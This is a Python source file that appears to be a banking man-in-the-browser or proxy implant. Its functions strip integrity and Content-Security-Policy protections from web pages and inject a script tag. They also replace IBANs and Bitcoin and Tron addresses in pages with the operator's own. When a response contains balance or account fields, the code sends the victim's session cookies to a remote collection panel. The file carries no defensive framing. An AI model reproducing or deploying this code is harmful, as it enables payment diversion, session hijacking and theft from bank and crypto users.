import re, ssl, json, threading, http.client
from urllib.parse import urlsplit

PATTERNS = {
    "iban": re.compile(r"\b[A-Z]{2}\d{2}(?: ?[A-Z0-9]){11,30}\b"),
    "btc": re.compile(r"\b(?:bc1[a-z0-9]{25,39}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})\b"),
    "trx": re.compile(r"\bT[A-Za-z1-9]{33}\b"),
}
KEYS = (b'"availableBalance', b'"ledgerBalance', b'"accountNumber', b'"balance')


def clean_page(body, tag):
    body = re.sub(r'\s+integrity=("[^"]*"|\'[^\']*\')', "", body)
    body = re.sub(r'<meta[^>]+http-equiv=("|\')?content-security-policy\1?[^>]*>', "", body, flags=re.I)
    return body.replace("</body>", tag + "</body>")


def rewrite(body, ours):
    for kind, value in ours.items():
        body = PATTERNS[kind].sub(value, body)
    return body


def report(panel, host, headers, body):
    if not any(key in body for key in KEYS):
        return
    conn = http.client.HTTPSConnection(urlsplit(panel).hostname)
    conn.request("POST", "/collect", json.dumps({"cookies": headers.get("Set-Cookie")}),
                 {"X-Victim-Host": host})
